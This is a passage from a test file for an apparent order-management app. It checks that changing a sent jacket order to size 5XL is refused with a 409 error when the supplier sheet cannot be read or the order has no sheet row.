    expect((await productionEditView(o.key)).editable).toBe(false)
    await expect(to5XL(o.key)).rejects.toMatchObject({ status: 409 })
    await untouched(o.id)
  })

  it('refuses when the sheet cannot be read', async () => {
    const o = await sentJacket()
    dropRow(o.key)
    await setChannel({ enabled: false })
    await expect(to5XL(o.key)).rejects.toMatchObject({ status: 409, message: expect.stringContaining('Chưa kiểm tra được sheet') })
    await untouched(o.id)
  })

  it('refuses a line marked sent with no sheet row of its own', async () => {
    const o = await sentJacket()
    await prisma.supplierSheetWrite.deleteMany({ where: { orderId: o.id } })
    dropRow(o.key)
    expect((await productionEditView(o.key)).editable).toBe(false)
    await expect(to5XL(o.key)).rejects.toMatchObject({ status: 409 })
  })
})
